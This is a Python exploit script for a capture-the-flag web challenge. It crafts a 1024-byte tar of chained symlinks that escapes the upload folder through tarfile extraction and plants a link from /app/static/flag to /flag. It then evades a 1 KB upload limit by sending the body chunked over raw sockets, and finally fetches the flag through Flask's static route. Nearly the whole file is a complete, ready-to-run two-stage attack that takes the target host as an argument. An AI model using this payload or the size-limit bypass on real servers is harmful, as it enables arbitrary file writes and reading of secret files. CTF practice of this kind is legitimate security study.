#!/usr/bin/env python3
"""
The Real TARget - CTF Exploit
==============================
Vulnerability: Tar Symlink Chaining (CVE-2007-4559 family)
  - tarfile.extractall() without filter= argument follows symlinks
  - We can escape UPLOAD_FOLDER and write symlinks anywhere writable

Attack Plan:
  Entry 1: 'escape'              SYMLINK -> /app
  Entry 2: 'escape/static/flag' SYMLINK -> /flag

  tarfile follows 'escape' symlink when extracting entry 2,
  so it creates /app/static/ dir + /app/static/flag -> /flag

  Flask then serves /static/flag via its default static file handler,
  which reads /flag through the symlink => FLAG!

Size Bypass:
  MAX_CONTENT_LENGTH = 1024 bytes, but multipart body = ~1103 bytes
  Werkzeug only checks Content-Length header, NOT actual body size
  => Use Transfer-Encoding: chunked (no Content-Length header)
"""

import socket
import io
import tarfile
import warnings
import sys

# ─── CONFIG ───────────────────────────────────────────────────────────────────
TARGET_HOST = "chall.blackpinker.com"   # Change to actual target IP
TARGET_PORT = 20763
# ──────────────────────────────────────────────────────────────────────────────


def make_tar_header(name, typeflag=b'2', linkname=b'', size=0, mode=0o755):
    """Build a raw 512-byte POSIX tar header."""
    if isinstance(name, str):    name     = name.encode()
    if isinstance(linkname, str): linkname = linkname.encode()

    header = bytearray(512)
    header[0:100]   = name[:100].ljust(100, b'\0')        # name
    header[100:108] = f'{mode:07o}\0'.encode()             # mode
    header[108:116] = b'0000000\0'                         # uid
    header[116:124] = b'0000000\0'                         # gid
    header[124:136] = f'{size:011o}\0'.encode()            # size
    header[136:148] = b'00000000000\0'                     # mtime
    header[148:156] = b'        '                          # checksum (placeholder)
    header[156:157] = typeflag                             # type flag
    header[157:257] = linkname[:100].ljust(100, b'\0')     # linkname
    header[257:263] = b'ustar '                            # magic
    header[263:265] = b' \0'                               # version

    checksum = sum(header)
    header[148:156] = f'{checksum:06o}\0 '.encode()
    return bytes(header)


def craft_payload():
    """
    Build malicious 1024-byte tar (exactly 2 × 512-byte headers, no EOA).
    """
    h1 = make_tar_header('escape',              typeflag=b'2', linkname='/app')
    h2 = make_tar_header('escape/static/flag',  typeflag=b'2', linkname='/flag')
    tar_data = h1 + h2
    assert len(tar_data) == 1024, f"Expected 1024, got {len(tar_data)}"

    # Quick sanity check
    with warnings.catch_warnings():
        warnings.simplefilter('ignore')
        buf = io.BytesIO(tar_data)
        with tarfile.open(fileobj=buf, mode='r') as tar:
            members = tar.getmembers()
    assert len(members) == 2, "Tar parse sanity failed"
    print(f"[+] Tar payload crafted ({len(tar_data)} bytes):")
    for m in members:
        print(f"    {m.name!r:35s} -> {m.linkname!r}")
    return tar_data


def build_chunked_multipart(tar_data, boundary=b'x', filename=b'e.tar'):
    """
    Build a chunked-encoded multipart/form-data HTTP body.
    No Content-Length header => Werkzeug's 1KB limit is not enforced.
    """
    body = (
        b'--' + boundary + b'\r\n'
        b'Content-Disposition: form-data; name="file"; filename="' + filename + b'"\r\n'
        b'\r\n'
        + tar_data +
        b'\r\n--' + boundary + b'--\r\n'
    )
    # Chunked encoding: <hex size>\r\n<data>\r\n0\r\n\r\n
    chunk = f'{len(body):x}\r\n'.encode() + body + b'\r\n'
    chunked_body = chunk + b'0\r\n\r\n'

    headers = (
        f'POST /untar HTTP/1.1\r\n'
        f'Host: {TARGET_HOST}:{TARGET_PORT}\r\n'
        f'Content-Type: multipart/form-data; boundary=x\r\n'
        f'Transfer-Encoding: chunked\r\n'
        f'Connection: close\r\n'
        f'\r\n'
    ).encode() + chunked_body

    print(f"[+] Multipart body: {len(body)} bytes (>1024, bypassed via chunked)")
    return headers


def send_raw(host, port, data):
    """Send raw bytes over TCP and return response."""
    s = socket.create_connection((host, port), timeout=10)
    s.sendall(data)
    resp = b''
    while True:
        chunk = s.recv(4096)
        if not chunk:
            break
        resp += chunk
    s.close()
    return resp.decode(errors='replace')


def send_stage1(tar_data):
    """POST /untar with the malicious tar to plant the symlink."""
    print(f"\n[*] Stage 1: Uploading malicious tar to plant /app/static/flag -> /flag")
    raw = build_chunked_multipart(tar_data)
    resp = send_raw(TARGET_HOST, TARGET_PORT, raw)
    print(f"[+] Response:\n{resp.split(chr(13)+chr(10)+chr(13)+chr(10), 1)[-1].strip()}")
    return 'successfully' in resp.lower() or '200' in resp


def send_stage2():
    """GET /static/flag — Flask serves /flag through the planted symlink."""
    print(f"\n[*] Stage 2: Reading flag via /static/flag")
    req = (
        f'GET /static/flag HTTP/1.1\r\n'
        f'Host: {TARGET_HOST}:{TARGET_PORT}\r\n'
        f'Connection: close\r\n'
        f'\r\n'
    ).encode()
    resp = send_raw(TARGET_HOST, TARGET_PORT, req)
    body = resp.split('\r\n\r\n', 1)[-1].strip()
    print(f"[+] Response body: {body!r}")
    return body


if __name__ == '__main__':
    if len(sys.argv) >= 2:
        TARGET_HOST = sys.argv[1]
    if len(sys.argv) >= 3:
        TARGET_PORT = int(sys.argv[2])

    print("=" * 55)
    print("  The Real TARget — Exploit (Tar Symlink Chain)")
    print(f"  Target: {TARGET_HOST}:{TARGET_PORT}")
    print("=" * 55)

    tar_data = craft_payload()
    ok = send_stage1(tar_data)

    if ok:
        flag = send_stage2()
        if flag:
            print(f"\n[★] FLAG: {flag}")
        else:
            print("\n[-] Stage 2 failed — symlink may not have been created")
    else:
        print("\n[-] Stage 1 failed — upload rejected")